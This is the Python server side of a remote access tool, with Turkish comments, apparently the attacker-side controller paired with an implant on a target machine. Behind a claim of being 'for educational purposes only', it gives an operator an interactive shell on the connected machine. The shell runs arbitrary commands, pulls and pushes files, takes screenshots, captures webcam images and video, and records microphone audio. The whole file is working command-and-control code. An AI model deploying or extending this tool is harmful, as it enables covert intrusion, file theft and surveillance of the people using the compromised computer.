#!/usr/bin/env python3
"""
🔒 ETHICAL REMOTE ACCESS TOOL - SERVER
SADECE EĞİTİM AMAÇLIDIR - KENDİ SİSTEMİNDE KULLAN
"""

import socket
import json
import base64
import os
from datetime import datetime

class Server:
    def __init__(self, ip, port):
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.bind((ip, port))
        self.socket.listen(1)
        print(f"[+] {ip}:{port} dinleniyor...")

    def send_command(self, conn, command, args=None):
        try:
            data = {"command": command, "args": args or []}
            conn.send(json.dumps(data).encode())
        except Exception as e:
            print(f"Komut gönderme hatası: {e}")

    def receive_response(self, conn):
        try:
            json_data = ""
            while True:
                chunk = conn.recv(1024000).decode()  # Büyük dosyalar için
                if not chunk:
                    break
                json_data += chunk
                try:
                    data = json.loads(json_data)
                    return data.get("output", "Çıktı yok")
                except json.JSONDecodeError:
                    continue
        except Exception as e:
            print(f"Yanıt alma hatası: {e}")
            return None

    def save_media_file(self, data, file_type, extension):
        """Gelen medya dosyalarını kaydet"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"{file_type}_{timestamp}.{extension}"
            
            with open(filename, "wb") as f:
                f.write(base64.b64decode(data))
            
            file_size = os.path.getsize(filename)
            print(f"[+] {file_type} kaydedildi: {filename} ({file_size} bytes)")
            return f"{file_type} kaydedildi: {filename}"
            
        except Exception as e:
            return f"Kaydetme hatası: {e}"

    def start(self):
        conn, addr = self.socket.accept()
        print(f"[+] Bağlantı geldi: {addr}")

        try:
            while True:
                try:
                    user_input = input("Shell> ").strip()
                    if not user_input:
                        continue

                    parts = user_input.split()
                    command = parts[0]
                    args = parts[1:] if len(parts) > 1 else []

                    if command == "exit":
                        self.send_command(conn, "exit")
                        break
                    elif command == "download":
                        if args:
                            self.send_command(conn, "download", args)
                            response = self.receive_response(conn)
                            if response and not response.startswith("Hata"):
                                filename = args[0].split("/")[-1] if "/" in args[0] else args[0]
                                with open(filename, "wb") as f:
                                    f.write(base64.b64decode(response))
                                print(f"[+] Dosya indirildi: {filename}")
                            else:
                                print(response)
                        else:
                            print("Kullanım: download <uzak_dosya>")
                    elif command == "upload":
                        if len(args) >= 2:
                            try:
                                with open(args[0], "rb") as f:
                                    file_content = base64.b64encode(f.read()).decode()
                                self.send_command(conn, "upload", [args[1], file_content])
                                print(self.receive_response(conn))
                            except Exception as e:
                                print(f"Upload hatası: {e}")
                        else:
                            print("Kullanım: upload <yerel_dosya> <uzak_yol>")
                    elif command == "screenshot":
                        self.send_command(conn, "screenshot")
                        response = self.receive_response(conn)
                        if response and not response.startswith("Hata"):
                            self.save_media_file(response, "screenshot", "png")
                        else:
                            print(response)
                    elif command == "camera":
                        self.send_command(conn, "camera")
                        response = self.receive_response(conn)
                        if response and not response.startswith("Hata"):
                            self.save_media_file(response, "camera", "jpg")
                        else:
                            print(response)
                    elif command == "record_audio":
                        duration = args[0] if args else "10"
                        self.send_command(conn, "record_audio", [duration])
                        response = self.receive_response(conn)
                        if response and not response.startswith("Hata"):
                            self.save_media_file(response, "audio", "wav")
                        else:
                            print(response)
                    elif command == "webcam_video":
                        duration = args[0] if args else "5"
                        self.send_command(conn, "webcam_video", [duration])
                        response = self.receive_response(conn)
                        if response and not response.startswith("Hata"):
                            self.save_media_file(response, "webcam_video", "avi")
                        else:
                            print(response)
                    else:
                        # Normal komut
                        self.send_command(conn, command, args)
                        response = self.receive_response(conn)
                        if response:
                            print(response)

                except KeyboardInterrupt:
                    print("\n[!] Bağlantı kapatılıyor...")
                    self.send_command(conn, "exit")
                    break
                except Exception as e:
                    print(f"Hata: {e}")

        finally:
            conn.close()
            self.socket.close()

if __name__ == "__main__":
    # KALİ'NİN IP'SİNİ YAZ
    server = Server("LOCAL_IP_ADDRESS", 8080)
    server.start()
